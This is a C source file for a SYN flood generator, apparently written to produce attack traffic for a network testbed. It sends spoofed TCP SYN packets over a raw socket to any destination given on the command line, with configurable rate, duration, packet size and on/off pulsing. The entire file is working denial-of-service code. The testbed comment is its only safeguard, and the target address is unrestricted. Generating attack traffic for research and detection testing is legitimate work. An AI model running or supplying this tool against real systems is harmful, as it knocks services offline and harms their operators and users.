/* SYN flood generator for the testbed. Sources are drawn from 198.18.0.0/15 (RFC 2544 benchmark range),
   which is blackholed on the host so that SYN-ACKs never leave the machine. */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <time.h>
#include <unistd.h>
#include <arpa/inet.h>
#include <netinet/ip.h>
#include <netinet/tcp.h>
#include <sys/socket.h>
static uint16_t csum(const void *d, int n, uint32_t s){const uint16_t*p=d;while(n>1){s+=*p++;n-=2;}if(n)s+=*(uint8_t*)p;while(s>>16)s=(s&0xffff)+(s>>16);return ~s;}
static double now(){struct timespec t;clock_gettime(CLOCK_MONOTONIC,&t);return t.tv_sec+t.tv_nsec*1e-9;}
static uint64_t x=88172645463325252ULL; static uint32_t rnd(){x^=x<<13;x^=x>>7;x^=x<<17;return (uint32_t)x;}
int main(int c,char**v){
 if(c<10){fprintf(stderr,"dst port pps dur wmin wmax pmin pmax on_off seed\n");return 1;}
 const char*dst=v[1]; int port=atoi(v[2]); double pps=atof(v[3]),dur=atof(v[4]); int wmin=atoi(v[5]),wmax=atoi(v[6]),pmin=atoi(v[7]),pmax=atoi(v[8]); double onoff=atof(v[9]); x^=strtoull(v[10],0,10)*2654435761ULL;
 int s=socket(AF_INET,SOCK_RAW,IPPROTO_RAW); if(s<0){perror("socket");return 1;}
 struct sockaddr_in to={.sin_family=AF_INET,.sin_port=htons(port)}; inet_pton(AF_INET,dst,&to.sin_addr);
 char pkt[1500]; double t0=now(),next=t0; long n=0;
 while(now()-t0<dur){
  double t=now()-t0; if(onoff>0 && ((long)(t/onoff))%2==1){usleep(2000);next=now();continue;}
  int pl=pmin+(pmax>pmin?rnd()%(pmax-pmin+1):0), w=wmin+(wmax>wmin?rnd()%(wmax-wmin+1):0);
  memset(pkt,0,60+pl); struct iphdr*ip=(void*)pkt; struct tcphdr*tc=(void*)(pkt+20);
  ip->ihl=5;ip->version=4;ip->ttl=64;ip->protocol=IPPROTO_TCP;ip->tot_len=htons(40+pl);ip->id=htons(rnd());
  ip->saddr=htonl((198u<<24)|(18u<<16)|(rnd()&0x1ffff)); ip->daddr=to.sin_addr.s_addr;
  tc->source=htons(1024+rnd()%60000);tc->dest=htons(port);tc->seq=htonl(rnd());tc->doff=5;tc->syn=1;tc->window=htons(w);
  struct{uint32_t s,d;uint8_t z,p;uint16_t l;}ph={ip->saddr,ip->daddr,0,IPPROTO_TCP,htons(20+pl)};
  char buf[1600]; memcpy(buf,&ph,12); memcpy(buf+12,tc,20+pl); tc->check=csum(buf,32+pl,0);
  sendto(s,pkt,40+pl,0,(void*)&to,sizeof to); n++;
  if(pps>0){next+=1.0/pps; double d=next-now(); if(d>0.0002) usleep((useconds_t)(d*1e6)); }
 }
 printf("%ld\n",n); return 0;}
